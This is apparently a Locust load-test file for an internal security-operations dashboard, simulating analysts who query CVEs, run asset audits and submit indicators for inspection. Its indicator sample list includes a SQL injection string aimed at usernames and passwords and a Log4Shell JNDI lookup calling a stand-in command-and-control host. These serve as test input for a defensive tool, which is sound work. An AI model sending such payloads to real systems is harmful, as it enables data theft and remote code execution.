import random
from locust import HttpUser, between, task

AUDIT_TARGETS = [
    {"target_host": "edge-gw-01.warden.internal", "software_stack": "nginx, openssh, golang-ssh", "exposure": "EXTERNAL"},
    {"target_host": "app-core-02.warden.internal", "software_stack": "tomcat, nginx, redis", "exposure": "EXTERNAL"},
    {"target_host": "db-vault-03.warden.internal", "software_stack": "postgresql, openssh", "exposure": "INTERNAL"},
    {"target_host": "bastion-04.warden.internal", "software_stack": "openssh, golang-ssh", "exposure": "EXTERNAL"},
]

IOC_SAMPLES = [
    "198.51.100.66",
    "admin' OR '1'='1' UNION SELECT username,password FROM users--",
    "${jndi:ldap://c2-dropper.example/exp}",
    "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
    "api.warden.internal",
]


class WardenSecOpsUser(HttpUser):
    """
    Simulates concurrent SOC analysts and automated scanners against WARDEN.
    Usage:
      Normal load: locust -f loadtest/locustfile.py --host http://<MINIKUBE-OR-EC2-IP>:30080 -u 10 -r 2 -t 2m --headless
      High load:   locust -f loadtest/locustfile.py --host http://<MINIKUBE-OR-EC2-IP>:30080 -u 80 -r 10 -t 4m --headless
    """

    wait_time = between(0.2, 0.8)

    @task(2)
    def view_dashboard(self):
        self.client.get("/", name="GET / (Dashboard)")

    @task(2)
    def fetch_overview_api(self):
        self.client.get("/api/overview", name="GET /api/overview")

    @task(2)
    def filter_critical_cves(self):
        self.client.get("/vulnerabilities?severity=CRITICAL", name="GET /vulnerabilities?severity=CRITICAL")

    @task(5)
    def execute_deep_asset_audit(self):
        target = dict(random.choice(AUDIT_TARGETS))
        target["deep_scan"] = True
        self.client.post("/api/audit", json=target, name="POST /api/audit (Deep Crypto Audit)")

    @task(3)
    def execute_ioc_inspection(self):
        payload = {
            "indicator": random.choice(IOC_SAMPLES),
            "deep_scan": True,
            "auto_escalate": False,
        }
        self.client.post("/api/ioc", json=payload, name="POST /api/ioc (IOC Inspection)")
